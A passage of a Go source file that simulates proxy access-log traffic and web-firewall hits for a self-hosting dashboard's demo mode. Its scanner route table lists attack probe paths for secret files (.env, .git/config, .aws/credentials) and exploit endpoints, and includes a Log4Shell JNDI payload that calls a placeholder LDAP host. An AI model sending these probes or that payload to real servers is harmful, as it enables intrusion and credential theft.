package main

// Anfragen-Generator des Demo-Modus, übernommen aus PK95 Core (app/Demo/Apps/ProxyDemo.php, v1.39.0):
// Büro-PCs, Sync-Clients, Mitarbeiter von unterwegs, Uptime-Monitor, Bots, Scanner, Besucher von
// Freigabelinks, dazu Treffer der Web-Firewall und ein Ausfall von Paperless. Die Zahlen sind
// deterministisch pro Minute (bzw. pro 7-Minuten-Slot der WAF), aber nicht dieselben wie in PHP.

import (
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"math"
	"math/rand/v2"
	"slices"
	"strconv"
	"strings"
	"sync"
	"time"
)

const (
	// Öffentliche IPv4 des Büros: Anfragen „direkt auf die IP“ haben sie als Host.
	demoPublicIP = "198.51.100.24"
	// Paperless-ngx fiel 4 Minuten lang aus, etwa 6 Stunden vor dem Start der Demo.
	demoOutageStart = (6*3600 + 4*60) * 1000
	demoOutageEnd   = 6 * 3600 * 1000
	// IDs des Access-Logs: Minuten seit dieser, 256 pro Minute.
	demoIDBaseMinute = 29_000_000
	// WAF: ein Treffer pro 7-Minuten-Slot, in etwa einem Drittel der Slots.
	demoWafSlotMs = 420_000
)

// demoRate: Anfragen pro Sekunde je Ortsstunde an einem Werktag.
var demoRate = [24]float64{0.16, 0.14, 0.13, 0.13, 0.14, 0.18, 0.35, 0.85, 1.55, 1.7, 1.65, 1.55, 1.15, 1.45, 1.6, 1.5, 1.25, 0.85, 0.55, 0.45, 0.4, 0.32, 0.24, 0.19}

const (
	demoUAChrome  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"
	demoUAEdge    = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36 Edg/143.0.0.0"
	demoUAFirefox = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0"
	demoUASafari  = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Safari/605.1.15"
	demoUAIPhone  = "Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1"
	demoUAAndroid = "Mozilla/5.0 (Linux; Android 16; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.52 Mobile Safari/537.36"
	demoUAGit     = "git/2.52.0"
	demoUAVault   = "Bitwarden_Mobile/2026.11.0 (iOS 26.1; Model iPhone)"
	demoUAUptime  = "Uptime-Monitor/1.0"
	demoUptimeIP  = "192.168.10.5"
)

// demoClient: wer Anfragen schickt (Land, Benutzer, User-Agent je nach Liste).
type demoClient struct{ ip, country, user, ua string }

// Büro-PCs (dieselben Adressen wie in PK95 DNS).
var demoLanPCs = []demoClient{
	{"192.168.10.101", "LAN", "a.schmidt", demoUAChrome}, {"192.168.10.102", "LAN", "j.weber", demoUAFirefox},
	{"192.168.10.103", "LAN", "s.wagner", demoUAChrome}, {"192.168.10.104", "LAN", "m.hoffmann", demoUAFirefox},
	{"192.168.10.105", "LAN", "d.koch", demoUAFirefox}, {"192.168.10.110", "LAN", "l.richter", demoUAEdge},
	{"192.168.10.111", "LAN", "l.fischer", demoUAEdge}, {"192.168.10.112", "LAN", "j.schaefer", demoUAChrome},
	{"192.168.10.113", "LAN", "f.neumann", demoUAChrome}, {"192.168.10.114", "LAN", "t.becker", demoUASafari},
	{"192.168.10.150", "LAN", "a.schmidt", demoUAIPhone}, {"192.168.10.151", "LAN", "j.weber", demoUAIPhone},
	{"192.168.10.153", "LAN", "s.wagner", demoUAIPhone}, {"192.168.10.152", "LAN", "t.becker", demoUAAndroid},
}

// Mitarbeiter außerhalb des Büros.
var demoRemote = []demoClient{
	{"198.51.100.41", "DE", "a.schmidt", demoUAChrome}, {"198.51.100.57", "DE", "s.wagner", demoUAIPhone},
	{"198.51.100.63", "DE", "j.weber", demoUAAndroid}, {"198.51.100.78", "DE", "t.becker", demoUASafari},
	{"198.51.100.85", "DE", "m.hoffmann", demoUAFirefox}, {"198.51.100.92", "DE", "d.koch", demoUAFirefox},
	{"2001:db8:7a3c:4e00::1f", "DE", "m.hoffmann", demoUAIPhone}, {"198.51.100.117", "DE", "l.fischer", demoUAEdge},
	{"192.0.2.140", "AT", "s.wagner", demoUAIPhone}, {"192.0.2.151", "CH", "a.schmidt", demoUAIPhone},
	{"192.0.2.163", "NL", "t.becker", demoUASafari},
}

// Länder der Besucher von Freigabelinks und Statusseite (192.0.2.20 und folgende).
var demoExternalCountries = []string{"DE", "DE", "DE", "DE", "DE", "DE", "AT", "CH", "DE", "FR", "NL", "DE", "GB", "DE", "PL", "IT", "DE", "ES", "DK", "US", "DE", "SE", "BE", "DE", "CZ"}

// Suchmaschinen und KI-Crawler.
var demoBots = []demoClient{
	{"192.0.2.201", "US", "", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
	{"192.0.2.205", "US", "", "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)"},
	{"192.0.2.210", "US", "", "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)"},
	{"192.0.2.215", "SG", "", "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)"},
	{"192.0.2.220", "US", "", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15 (Applebot/0.1; +http://www.apple.com/go/applebot)"},
}

// Scanner und Angreifer.
var demoScanners = []demoClient{
	{"203.0.113.9", "VN", "", "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36"},
	{"203.0.113.17", "US", "", "Mozilla/5.0 zgrab/0.x"},
	{"203.0.113.28", "NL", "", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"},
	{"203.0.113.41", "BR", "", "python-requests/2.32.5"},
	{"203.0.113.53", "IN", "", "curl/8.17.0"},
	{"203.0.113.66", "US", "", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"},
	{"203.0.113.77", "NL", "", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"},
	{"203.0.113.88", "FR", "", "Go-http-client/1.1"},
	{"203.0.113.102", "GB", "", "Mozilla/5.0 (X11; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0"},
	{"203.0.113.119", "UA", "", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"},
	{"203.0.113.150", "SG", "", "masscan/1.3 (https://github.com/robertdavidgraham/masscan)"},
	{"203.0.113.212", "BR", "", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36"},
	{"192.0.2.188", "US", "", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36"},
	{"192.0.2.41", "IN", "", "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"},
}

var demoUASync = []string{
	"Mozilla/5.0 (Windows) mirall/4.0.3 (Nextcloud, windows-10.0.26100 ClientArchitecture: x86_64 OsArchitecture: x86_64)",
	"Mozilla/5.0 (Android) Nextcloud-android/32.0.1",
	"Mozilla/5.0 (iOS) Nextcloud-iOS/7.1.2",
	"Mozilla/5.0 (Macintosh) mirall/4.0.3 (Nextcloud, macos-26.1 ClientArchitecture: arm64 OsArchitecture: arm64)",
}

// Ausgedachte Freigabe-Tokens aus der Core-Demo.
var demoShareTokens = []string{"kR7mXq2Lp9sAbC4", "Tz3fWn8YbQe6Hj1", "pL5dVc9MsKa2Rx7", "Ge4hNt7ZuWq3Fy8"}

var demoIcons = []string{"github.com", "microsoft.com", "telekom.de", "ionos.de", "paypal.com", "amazon.de"}

// demoRoute: was angefragt wird. bytesIn 0 = zufällig 180–900 (Header).
type demoRoute struct {
	w       int
	method  string
	path    string
	status  int
	bytes   int64
	page    bool
	ms      float64
	bytesIn int64
}

func demoRt(w int, method, path string, status int, bytes int64, page bool, ms float64, in ...int64) demoRoute {
	r := demoRoute{w: w, method: method, path: path, status: status, bytes: bytes, page: page, ms: ms}
	if len(in) > 0 {
		r.bytesIn = in[0]
	}
	return r
}

var demoRoutes = map[string][]demoRoute{
	"nextcloud.muster.example": {
		demoRt(10, "GET", "/apps/files/", 200, 46000, true, 140), demoRt(4, "GET", "/apps/dashboard/", 200, 39000, true, 160),
		demoRt(3, "GET", "/apps/calendar/", 200, 33000, true, 120), demoRt(2, "GET", "/apps/spreed/", 200, 31000, true, 130),
		demoRt(2, "GET", "/apps/files/?dir=/Vertrieb/Angebote%202026", 200, 47000, true, 150), demoRt(2, "GET", "/apps/files/?dir=/Buchhaltung/Rechnungen", 200, 47000, true, 150),
		demoRt(1, "GET", "/login", 200, 14500, true, 60), demoRt(1, "POST", "/login", 303, 0, false, 380, 900),
		demoRt(14, "GET", "/ocs/v2.php/apps/notifications/api/v2/notifications?format=json", 200, 900, false, 35),
		demoRt(8, "PUT", "/ocs/v2.php/apps/user_status/api/v1/heartbeat?format=json", 200, 420, false, 30, 60),
		demoRt(10, "GET", "/dist/core-common.js?v=8f2b4c1e", 304, 0, false, 3), demoRt(6, "GET", "/apps/theming/image/logo?v=12", 304, 0, false, 4),
		demoRt(6, "PROPFIND", "/remote.php/dav/files/{user}/", 207, 8500, false, 60),
		demoRt(3, "GET", "/remote.php/dav/files/{user}/Allgemein/Preisliste%202026.xlsx", 200, 420000, false, 90),
		demoRt(2, "PUT", "/remote.php/dav/files/{user}/Scans/Scan_{n}.pdf", 201, 0, false, 240, 850000),
		demoRt(2, "GET", "/apps/richdocuments/index?fileId={n}", 200, 52000, true, 210), demoRt(3, "GET", "/core/preview?fileId={n}&x=250&y=250", 200, 18000, false, 70),
	},
	"nextcloud-sync": {
		demoRt(10, "PROPFIND", "/remote.php/dav/files/{user}/", 207, 6200, false, 55),
		demoRt(8, "GET", "/ocs/v2.php/apps/notifications/api/v2/notifications?format=json", 200, 900, false, 30),
		demoRt(5, "GET", "/status.php", 200, 180, false, 8), demoRt(4, "GET", "/ocs/v1.php/cloud/capabilities?format=json", 200, 6400, false, 25),
		demoRt(3, "GET", "/remote.php/dav/files/{user}/Vertrieb/Kundenliste.xlsx", 200, 240000, false, 80),
		demoRt(2, "PUT", "/remote.php/dav/files/{user}/Dokumente/Notizen.md", 201, 0, false, 90, 4200),
		demoRt(2, "PROPFIND", "/remote.php/dav/files/{user}/Technik/", 207, 14000, false, 70),
		demoRt(1, "MOVE", "/remote.php/dav/uploads/{user}/{n}/.file", 201, 0, false, 180),
	},
	"nextcloud-share": {
		demoRt(6, "GET", "/index.php/s/{token}", 200, 28000, true, 120), demoRt(3, "GET", "/index.php/s/{token}/download", 200, 6800000, false, 900),
		demoRt(4, "GET", "/dist/core-common.js?v=8f2b4c1e", 200, 410000, false, 6), demoRt(2, "GET", "/index.php/s/{token}/preview", 200, 64000, false, 80),
	},
	"vault.muster.example": {
		demoRt(5, "GET", "/", 200, 9100, true, 18), demoRt(10, "GET", "/api/sync?excludeDomains=true", 200, 64000, false, 45),
		demoRt(6, "GET", "/api/accounts/revision-date", 200, 13, false, 6), demoRt(3, "POST", "/identity/connect/token", 200, 2400, false, 320, 700),
		demoRt(4, "GET", "/icons/{icon}/icon.png", 200, 3200, false, 25), demoRt(3, "GET", "/app/main.{hash}.js", 304, 0, false, 3),
	},
	"vault-app": {
		demoRt(10, "GET", "/api/sync?excludeDomains=true", 200, 64000, false, 45), demoRt(6, "GET", "/api/accounts/revision-date", 200, 13, false, 6),
		demoRt(2, "POST", "/identity/connect/token", 200, 2400, false, 310, 700), demoRt(3, "GET", "/api/config", 200, 1800, false, 9),
	},
	"git.muster.example": {
		demoRt(6, "GET", "/muster/website", 200, 38000, true, 90), demoRt(5, "GET", "/muster/infrastruktur/src/branch/main/ansible", 200, 34000, true, 110),
		demoRt(3, "GET", "/muster/infrastruktur/pulls", 200, 29000, true, 95), demoRt(3, "GET", "/muster/website/commits/branch/main", 200, 41000, true, 120),
		demoRt(2, "GET", "/user/login", 200, 12000, true, 40), demoRt(2, "GET", "/explore/repos", 200, 26000, true, 80),
		demoRt(8, "GET", "/assets/css/index.css?v=1.25.2", 304, 0, false, 4), demoRt(6, "GET", "/assets/js/index.js?v=1.25.2", 304, 0, false, 4),
		demoRt(3, "GET", "/api/v1/repos/muster/website/issues?state=open", 200, 9400, false, 35),
		demoRt(2, "POST", "/muster/infrastruktur/issues/14/comments", 303, 0, false, 140, 1600),
	},
	"git-client": {
		demoRt(8, "GET", "/muster/infrastruktur.git/info/refs?service=git-upload-pack", 200, 3800, false, 60),
		demoRt(5, "POST", "/muster/infrastruktur.git/git-upload-pack", 200, 184000, false, 240, 900),
		demoRt(3, "GET", "/muster/website.git/info/refs?service=git-upload-pack", 200, 2900, false, 55),
		demoRt(2, "POST", "/muster/website.git/git-receive-pack", 200, 1200, false, 420, 64000),
	},
	"wiki.muster.example": {
		demoRt(6, "GET", "/books/it-handbuch", 200, 24000, true, 90), demoRt(5, "GET", "/books/it-handbuch/page/vpn-einrichten", 200, 31000, true, 110),
		demoRt(4, "GET", "/books/personal/page/urlaubsantrag", 200, 27000, true, 95), demoRt(3, "GET", "/books/vertrieb/page/preisliste-und-rabatte", 200, 29000, true, 100),
		demoRt(3, "GET", "/search?term=drucker", 200, 22000, true, 180), demoRt(2, "GET", "/books/it-handbuch/page/drucker-einrichten", 200, 26000, true, 100),
		demoRt(2, "GET", "/", 200, 21000, true, 85), demoRt(1, "GET", "/login", 200, 9000, true, 30),
		demoRt(8, "GET", "/dist/app.js?version=v25.11", 304, 0, false, 3), demoRt(6, "GET", "/dist/styles.css?version=v25.11", 304, 0, false, 3),
		demoRt(3, "GET", "/uploads/images/gallery/2026-10/vpn-client.png", 200, 148000, false, 12),
		demoRt(2, "PUT", "/ajax/page/{n}/save-draft", 200, 240, false, 60, 9000),
	},
	"paperless.muster.example": {
		demoRt(5, "GET", "/dashboard", 200, 7400, true, 40), demoRt(4, "GET", "/documents?sort=created&reverse=1", 200, 7400, true, 40),
		demoRt(3, "GET", "/documents/{n}/details", 200, 7400, true, 45),
		demoRt(10, "GET", "/api/documents/?page=1&page_size=50&ordering=-created&truncate_content=true", 200, 42000, false, 160),
		demoRt(6, "GET", "/api/documents/{n}/thumb/", 200, 24000, false, 35), demoRt(4, "GET", "/api/ui_settings/", 200, 3100, false, 20),
		demoRt(4, "GET", "/api/tasks/?acknowledged=false", 200, 140, false, 15), demoRt(3, "GET", "/api/statistics/", 200, 900, false, 90),
		demoRt(2, "GET", "/api/documents/{n}/preview/", 200, 380000, false, 120), demoRt(1, "POST", "/api/documents/post_document/", 200, 40, false, 260, 1200000),
		demoRt(5, "GET", "/static/frontend/de-DE/main.js", 304, 0, false, 3),
	},
	"status.muster.example": {
		demoRt(6, "GET", "/status/muster", 200, 9800, true, 20), demoRt(10, "GET", "/api/public/status/muster", 200, 4300, false, 15),
		demoRt(3, "GET", "/assets/status-6d1f0a2c.js", 304, 0, false, 3), demoRt(1, "GET", "/", 302, 0, false, 3),
	},
	"home.muster.example": {
		demoRt(6, "GET", "/lovelace/0", 200, 6100, true, 30), demoRt(3, "GET", "/energy", 200, 6100, true, 30),
		demoRt(5, "GET", "/frontend_latest/app.{hash}.js", 304, 0, false, 4), demoRt(3, "GET", "/auth/providers", 200, 180, false, 12),
		demoRt(4, "GET", "/api/camera_proxy/camera.eingang?token={hash}", 200, 54000, false, 260),
	},
	"nas.muster.example": {
		demoRt(4, "GET", "/", 200, 5200, true, 25), demoRt(8, "POST", "/webapi/entry.cgi", 200, 2600, false, 45, 400),
		demoRt(3, "GET", "/webman/3rdparty/SynologyDrive/index.cgi", 200, 8800, true, 60),
	},
	"cloud.muster.example": {
		demoRt(6, "GET", "/", 301, 0, false, 1), demoRt(4, "GET", "/index.php/s/{token}", 301, 0, false, 1),
	},
	"bots": {
		demoRt(8, "GET", "/robots.txt", 200, 120, false, 3), demoRt(6, "GET", "/", 302, 0, false, 4), demoRt(3, "GET", "/login", 200, 14000, true, 50),
		demoRt(2, "GET", "/sitemap.xml", 404, 1900, false, 3), demoRt(2, "GET", "/favicon.ico", 200, 4300, false, 3),
	},
	"scan": {
		demoRt(8, "GET", "/.env", 404, 1900, false, 4), demoRt(6, "GET", "/wp-login.php", 404, 1900, false, 5), demoRt(4, "GET", "/.git/config", 404, 1900, false, 4),
		demoRt(3, "GET", "/phpmyadmin/index.php", 404, 1900, false, 5), demoRt(3, "POST", "/xmlrpc.php", 404, 1900, false, 5, 260),
		demoRt(3, "GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", 404, 1900, false, 4), demoRt(2, "GET", "/actuator/health", 404, 1900, false, 4),
		demoRt(2, "GET", "/cgi-bin/luci/;stok=/locale", 404, 1900, false, 4), demoRt(2, "GET", "/owa/auth/logon.aspx", 404, 1900, false, 5),
		demoRt(2, "GET", "/autodiscover/autodiscover.json?@zdi/Powershell", 404, 1900, false, 4), demoRt(6, "GET", "/", 404, 1900, false, 3),
		demoRt(3, "GET", "/robots.txt", 404, 1900, false, 3), demoRt(2, "GET", "/server-status", 404, 1900, false, 3),
		demoRt(2, "GET", "/.aws/credentials", 404, 1900, false, 3), demoRt(1, "GET", "/?x=${jndi:ldap://203.0.113.66:1389/a}", 403, 1900, false, 6),
	},
}

// Uptime-Monitor: Host → Pfad und Größe der Antwort.
var demoUptime = []struct {
	domain, path string
	bytes        int64
}{
	{"nextcloud.muster.example", "/status.php", 180}, {"vault.muster.example", "/alive", 32},
	{"git.muster.example", "/api/healthz", 120}, {"wiki.muster.example", "/status", 90},
	{"paperless.muster.example", "/favicon.ico", 15000}, {"status.muster.example", "/api/public/status/muster", 4300},
	{"home.muster.example", "/manifest.json", 1400},
}

// demoWeighted: Schlüssel mit ganzzahligen Gewichten.
type demoWeighted struct {
	keys []string
	cum  []int
}

func newDemoWeighted(pairs ...any) demoWeighted {
	var w demoWeighted
	total := 0
	for i := 0; i < len(pairs); i += 2 {
		total += pairs[i+1].(int)
		w.keys = append(w.keys, pairs[i].(string))
		w.cum = append(w.cum, total)
	}
	return w
}

func demoPickIndex(r *rand.Rand, cum []int) int {
	x := r.IntN(cum[len(cum)-1])
	for i, c := range cum {
		if x < c {
			return i
		}
	}
	return len(cum) - 1
}

func (w demoWeighted) pick(r *rand.Rand) string { return w.keys[demoPickIndex(r, w.cum)] }

// demoRouteTable: Routen mit Pfad ohne Query (wie ingest sie speichert) und kumulierten Gewichten.
type demoRouteTable struct {
	routes []demoRoute
	cum    []int
}

func (t *demoRouteTable) pick(r *rand.Rand) demoRoute { return t.routes[demoPickIndex(r, t.cum)] }

type demoUAInfo struct {
	client string
	bot    bool
}

// demoTables: einmal vorberechnet, danach nur gelesen.
type demoTables struct {
	routes                              map[string]*demoRouteTable
	profiles, lanDomains, remoteDomains demoWeighted
	botDomains, scanDomains             demoWeighted
	countries                           map[string]string
	ua                                  map[string]demoUAInfo
	hashes                              []string
	waf                                 []demoWafAttack
	wafCum                              []int
	wafHosts                            demoWeighted
}

const (
	demoProfLAN = iota
	demoProfSync
	demoProfRemote
	demoProfApps
	demoProfUptime
	demoProfBots
	demoProfScan
	demoProfRedirect
	demoProfExternal
)

var demoTab = sync.OnceValue(func() *demoTables {
	t := &demoTables{routes: map[string]*demoRouteTable{}, countries: map[string]string{}, ua: map[string]demoUAInfo{}}
	for name, routes := range demoRoutes {
		tab := &demoRouteTable{}
		total := 0
		for _, r := range routes {
			r.path = stripQuery(r.path)
			total += r.w
			tab.routes = append(tab.routes, r)
			tab.cum = append(tab.cum, total)
		}
		t.routes[name] = tab
	}
	t.profiles = newDemoWeighted("lan", 30, "sync", 14, "remote", 13, "apps", 5, "uptime", 16, "bots", 4, "scan", 9, "redirect", 3, "external", 6)
	t.lanDomains = newDemoWeighted("nextcloud.muster.example", 42, "wiki.muster.example", 18, "paperless.muster.example", 14,
		"git.muster.example", 10, "vault.muster.example", 8, "home.muster.example", 3, "nas.muster.example", 3, "status.muster.example", 2)
	t.remoteDomains = newDemoWeighted("nextcloud.muster.example", 38, "vault.muster.example", 18, "git.muster.example", 12,
		"wiki.muster.example", 14, "paperless.muster.example", 8, "home.muster.example", 10)
	t.botDomains = newDemoWeighted("status.muster.example", 40, "nextcloud.muster.example", 22, "vault.muster.example", 10,
		"git.muster.example", 14, "wiki.muster.example", 8, "shop.muster.example", 6)
	t.scanDomains = newDemoWeighted("nextcloud.muster.example", 12, "vault.muster.example", 8, "git.muster.example", 6,
		"wiki.muster.example", 6, "status.muster.example", 6, "home.muster.example", 5, demoPublicIP, 22, "", 14,
		"shop.muster.example", 8, "autodiscover.muster.example", 6, "mail.muster.example", 7)

	// Länder: externe Besucher zuerst, Scanner danach (192.0.2.41 ist in PHP beides, die Scanner-Angabe gilt).
	for k, c := range demoExternalCountries {
		t.countries["192.0.2."+strconv.Itoa(20+k)] = c
	}
	t.countries[demoUptimeIP] = "LAN"
	for _, list := range [][]demoClient{demoLanPCs, demoRemote, demoBots, demoScanners} {
		for _, c := range list {
			t.countries[c.ip] = c.country
		}
	}

	uas := []string{demoUAChrome, demoUAEdge, demoUAFirefox, demoUASafari, demoUAIPhone, demoUAAndroid, demoUAGit, demoUAVault, demoUAUptime}
	uas = append(uas, demoUASync...)
	for _, list := range [][]demoClient{demoBots, demoScanners} {
		for _, c := range list {
			uas = append(uas, c.ua)
		}
	}
	for _, ua := range uas {
		client, bot := classifyUA(ua)
		t.ua[ua] = demoUAInfo{truncate(client, 40), bot}
	}
	// {hash}: die ersten 10 Zeichen von md5("1") bis md5("6"), wie in PHP.
	for i := 1; i <= 6; i++ {
		sum := md5.Sum([]byte(strconv.Itoa(i)))
		t.hashes = append(t.hashes, hex.EncodeToString(sum[:])[:10])
	}

	total := 0
	for _, a := range demoWafAttackList {
		a.path = truncate(stripQuery(a.path), 500)
		a.minParanoia = 4
		for _, rule := range a.rules {
			points := demoCRSPoints[rule.Severity]
			a.detection += points
			if rule.Paranoia <= 1 {
				a.score += points
			}
			a.minParanoia = min(a.minParanoia, max(rule.Paranoia, 1))
		}
		total += a.w
		t.waf = append(t.waf, a)
		t.wafCum = append(t.wafCum, total)
	}
	t.wafHosts = newDemoWeighted("1", 30, "2", 20, "3", 12, "4", 12, "5", 8, "6", 10, "7", 8)
	return t
})

// demoTraffic erzeugt die Anfragen und WAF-Treffer der Demo; ohne eigenen Zustand, also nebenläufig nutzbar.
type demoTraffic struct {
	loc                  *time.Location
	outageFrom, outageTo int64
}

// newDemoTraffic: Generator relativ zum Start der Demo (start = Zeitpunkt des Starts, loc = Zeitzone für den Tagesgang).
func newDemoTraffic(start time.Time, loc *time.Location) *demoTraffic {
	if loc == nil {
		loc = time.UTC
	}
	ms := start.UnixMilli()
	return &demoTraffic{loc: loc, outageFrom: ms - demoOutageStart, outageTo: ms - demoOutageEnd}
}

// demoMix: stabiler 64-Bit-Hash (splitmix64).
func demoMix(x uint64) uint64 {
	x += 0x9e3779b97f4a7c15
	x = (x ^ (x >> 30)) * 0xbf58476d1ce4e5b9
	x = (x ^ (x >> 27)) * 0x94d049bb133111eb
	return x ^ (x >> 31)
}

// demoHash01: 0..1 aus Salz und Schlüssel, stabil.
func demoHash01(salt, key uint64) float64 {
	return float64(demoMix(demoMix(salt)^uint64(key))>>11) / (1 << 53)
}

func demoRng(salt, key uint64) *rand.Rand {
	return rand.New(rand.NewPCG(demoMix(salt^demoMix(key)), demoMix(key+salt)))
}

func demoUniform(r *rand.Rand, lo, hi float64) float64 { return lo + (hi-lo)*r.Float64() }

const (
	demoSaltDay = iota + 1
	demoSaltMinute
	demoSaltRows
	demoSaltWafHit
	demoSaltWaf
)

// minuteCount: Anzahl Anfragen in der Minute (Unix-Minute), wie ProxyDemo::minuteCount.
func (g *demoTraffic) minuteCount(minute int64) int {
	ts := minute*60 + 30
	_, off := time.Unix(ts, 0).In(g.loc).Zone()
	local := ts + int64(off)
	day := local / 86400
	hour := local % 86400 / 3600
	rate := demoRate[hour]
	if wd := (day + 4) % 7; wd == 0 || wd == 6 { // 0 = Sonntag
		rate = 0.12 + 0.4*rate
	}
	return int(math.Round(rate * 60 * (0.9 + 0.2*demoHash01(demoSaltDay, uint64(day))) * (0.85 + 0.3*demoHash01(demoSaltMinute, uint64(minute)))))
}

// minuteRows: die Anfragen dieser Minute, deterministisch (gleiche Minute → gleiche Zeilen), Zeitstempel innerhalb der Minute.
func (g *demoTraffic) minuteRows(minute int64) []RequestRow {
	count := g.minuteCount(minute)
	if count == 0 {
		return nil
	}
	t := demoTab()
	r := demoRng(demoSaltRows, uint64(minute))
	offsets := make([]int64, count)
	for i := range offsets {
		offsets[i] = r.Int64N(60_000)
	}
	slices.Sort(offsets)
	rows := make([]RequestRow, count)
	for i, off := range offsets {
		ts := minute*60_000 + off
		g.request(t, r, ts, &rows[i])
		rows[i].ID = (minute-demoIDBaseMinute)*256 + int64(i)
		rows[i].TS = ts
	}
	return rows
}

// request füllt eine Anfrage (ohne ID); ts legt sie zeitlich fest, im Ausfall antwortet Paperless mit 502.
func (g *demoTraffic) request(t *demoTables, r *rand.Rand, ts int64, row *RequestRow) {
	var ip, country, user, ua, domain, referer string
	var route demoRoute
	proto := "HTTP/2.0"
	switch demoPickIndex(r, t.profiles.cum) {
	case demoProfLAN:
		c := demoLanPCs[r.IntN(len(demoLanPCs))]
		ip, country, user, ua = c.ip, c.country, c.user, c.ua
		domain = t.lanDomains.pick(r)
		route = t.routes[domain].pick(r)
	case demoProfSync:
		var c demoClient
		if r.IntN(2) == 0 {
			c = demoLanPCs[r.IntN(10)]
		} else {
			c = demoRemote[r.IntN(len(demoRemote))]
		}
		ip, country, user = c.ip, c.country, c.user
		ua = demoUASync[r.IntN(len(demoUASync))]
		domain = "nextcloud.muster.example"
		route = t.routes["nextcloud-sync"].pick(r)
		if r.IntN(3) == 0 {
			proto = "HTTP/1.1"
		}
	case demoProfRemote:
		c := demoRemote[r.IntN(len(demoRemote))]
		ip, country, user, ua = c.ip, c.country, c.user, c.ua
		domain = t.remoteDomains.pick(r)
		route = t.routes[domain].pick(r)
		if r.IntN(4) == 0 {
			proto = "HTTP/3.0"
		}
	case demoProfApps:
		var c demoClient
		if r.IntN(3) == 0 {
			c = demoLanPCs[r.IntN(len(demoLanPCs))]
		} else {
			c = demoRemote[r.IntN(len(demoRemote))]
		}
		ip, country = c.ip, c.country
		if r.IntN(3) == 0 {
			ua, domain, proto = demoUAGit, "git.muster.example", "HTTP/1.1"
			route = t.routes["git-client"].pick(r)
		} else {
			ua, domain = demoUAVault, "vault.muster.example"
			route = t.routes["vault-app"].pick(r)
		}
	case demoProfUptime:
		u := demoUptime[r.IntN(len(demoUptime))]
		ip, country, ua, domain, proto = demoUptimeIP, "LAN", demoUAUptime, u.domain, "HTTP/1.1"
		route = demoRoute{w: 1, method: "GET", path: u.path, status: 200, bytes: u.bytes, ms: 4}
	case demoProfBots:
		c := demoBots[r.IntN(len(demoBots))]
		ip, country, ua, proto = c.ip, c.country, c.ua, "HTTP/1.1"
		domain = t.botDomains.pick(r)
		route = t.routes["bots"].pick(r)
		if domain == "shop.muster.example" {
			route.status, route.page = 404, false
		}
	case demoProfScan:
		c := demoScanners[r.IntN(len(demoScanners))]
		ip, country, ua = c.ip, c.country, c.ua
		domain = t.scanDomains.pick(r)
		if ip == "203.0.113.77" { // probiert Passwörter am Vaultwarden
			domain = "vault.muster.example"
			route = demoRt(1, "POST", "/identity/connect/token", 400, 180, false, 290, 700)
		} else {
			route = t.routes["scan"].pick(r)
			// Ein Host im Block-Modus weist die offensichtlichen Angriffe selbst ab.
			if (domain == "nextcloud.muster.example" || domain == "vault.muster.example" || domain == "wiki.muster.example") && r.IntN(4) == 0 {
				route.status = 403
			}
		}
		proto = "HTTP/1.1"
		if r.IntN(4) == 0 {
			proto = "HTTP/2.0"
		}
	case demoProfRedirect:
		if r.IntN(2) == 0 {
			c := demoRemote[r.IntN(len(demoRemote))]
			ip, country = c.ip, c.country
		} else {
			ip = "192.0.2." + strconv.Itoa(20+r.IntN(25))
		}
		ua = [...]string{demoUAChrome, demoUASafari, demoUAIPhone, demoUAFirefox}[r.IntN(4)]
		if r.IntN(3) == 0 { // http:// getippt oder verlinkt: Caddy leitet auf https um
			domain = [...]string{"nextcloud.muster.example", "wiki.muster.example", "status.muster.example", "vault.muster.example"}[r.IntN(4)]
			route = demoRt(1, "GET", "/", 308, 0, false, 0)
			proto = "HTTP/1.1"
		} else {
			domain = "cloud.muster.example"
			route = t.routes[domain].pick(r)
		}
	default: // Kunden und Partner: Freigabelinks und Statusseite
		ip = "192.0.2." + strconv.Itoa(20+r.IntN(25))
		ua = [...]string{demoUAChrome, demoUAChrome, demoUASafari, demoUAIPhone, demoUAAndroid, demoUAEdge, demoUAFirefox}[r.IntN(7)]
		if r.IntN(3) == 0 {
			domain = "status.muster.example"
			route = t.routes[domain].pick(r)
		} else {
			domain = "nextcloud.muster.example"
			route = t.routes["nextcloud-share"].pick(r)
			if r.IntN(4) == 0 {
